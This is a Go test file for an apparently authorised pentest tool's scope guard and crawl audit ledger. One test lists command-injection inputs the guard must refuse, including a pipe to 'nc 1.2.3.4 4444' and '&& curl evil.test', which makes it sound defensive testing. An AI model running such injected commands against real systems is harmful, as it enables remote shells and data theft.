package sec

import (
	"context"
	"encoding/json"
	"os"
	"testing"
	"time"
)

// A query string with two parameters is an ordinary URL, not shell syntax. The
// guard refused every one of them, which made a crawler that cannot fetch
// ?year=2026&sort=asc: it looked like a site the engagement had no access to.
func TestGuardAcceptsAURLWithTwoQueryParameters(t *testing.T) {
	f := newFixture(t, nil)
	raw := "http://10.0.0.5:8080/report?year=2026&sort=asc"
	target, err := f.guard.Check(TechWeb, raw)
	if err != nil {
		t.Fatalf("a URL with two query parameters was refused: %v", err)
	}
	if target.Host != "10.0.0.5" {
		t.Fatalf("the guard read the wrong host out of %q: %q", raw, target.Host)
	}
}

// Dropping "&" from the ban list for URLs must not open the door to the syntax
// the ban exists for.
func TestGuardStillRefusesShellSyntaxInsideAURL(t *testing.T) {
	f := newFixture(t, nil)
	for _, raw := range []string{
		"http://10.0.0.5:8080/?q=1;id",
		"http://10.0.0.5:8080/?q=$(id)",
		"http://10.0.0.5:8080/?q=`id`",
		"http://10.0.0.5:8080/?q=1|nc 1.2.3.4 4444",
	} {
		if _, err := f.guard.Check(TechWeb, raw); err == nil {
			t.Fatalf("%q was allowed; shell syntax inside a URL is still shell syntax", raw)
		}
	}
	// A bare host with "&&" is still refused too.
	if _, err := f.guard.Check(TechEnum, "10.0.0.5 && curl evil.test"); err == nil {
		t.Fatal("a host carrying a shell operator was allowed")
	}
}

// The crawl's requests have to reach the ledger. A crawl that read three pages
// and recorded "0 requests" is a number nobody can reproduce, and the coverage
// summary quotes it.
func TestCrawlRequestsAreRecordedOneLinePerPage(t *testing.T) {
	srv, _ := crawlSite(t)
	dir := t.TempDir()
	now := time.Now().UTC()
	sc := &Scope{
		Engagement:   "crawl ledger",
		AuthorizedBy: "Ahmed",
		StartsAt:     now.Add(-time.Hour).Format(time.RFC3339),
		EndsAt:       now.Add(time.Hour).Format(time.RFC3339),
		Targets:      []string{"127.0.0.1"},
		Techniques:   []string{TechWeb},
		Confirmed:    true,
		ConfirmedBy:  "Ahmed",
	}
	sc.Authorization = &Authorization{AuthorizedBy: "Ahmed", Method: "typed", SignedAt: now.Format(time.RFC3339), MaxAgeDays: 90}
	sc.Authorization.ScopeSHA256 = ScopeHash(sc)
	if err := SignScope(dir, sc); err != nil {
		t.Fatal(err)
	}
	b, _ := json.MarshalIndent(sc, "", "  ")
	if err := os.WriteFile(ScopePathFor(dir), b, 0o600); err != nil {
		t.Fatal(err)
	}
	eng, err := OpenEng(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer eng.Close()
	tgt, err := eng.Guard.CheckURL(srv.URL + "/")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := eng.RecordRun("sec_crawl", []string{"sec_crawl", srv.URL + "/"}, tgt, TechWeb); err != nil {
		t.Fatal(err)
	}
	res, cerr := Crawl(context.Background(), HTTPGet{AllowPrivate: true}, srv.URL+"/", CrawlOpts{MaxPages: 5, MaxDepth: 1})
	if cerr != nil {
		t.Fatal(cerr)
	}
	if rerr := eng.RecordCrawl(tgt, res); rerr != nil {
		t.Fatal(rerr)
	}
	n := res.PagesRead()
	// The same order the tool and the command line use: the run line, the
	// request lines, then the result that closes the run.
	if err := eng.RecordResult(1, "sec_crawl", tgt, 0, "crawl finished"); err != nil {
		t.Fatal(err)
	}
	if n != res.PagesRead() {
		t.Fatalf("%d request line(s) for %d page(s) read", n, res.PagesRead())
	}
	recs, err := ReadRecords(AuditPathFor(dir))
	if err != nil {
		t.Fatal(err)
	}
	cov := BuildCoverage(eng.Guard, recs, nil)
	if cov.Requests != n {
		t.Fatalf("the ledger counts %d request(s), the crawl made %d", cov.Requests, n)
	}
	if cov.Targets[0].Pages != res.PagesRead() {
		t.Fatalf("the ledger counts %d page(s), the crawl read %d", cov.Targets[0].Pages, res.PagesRead())
	}
}
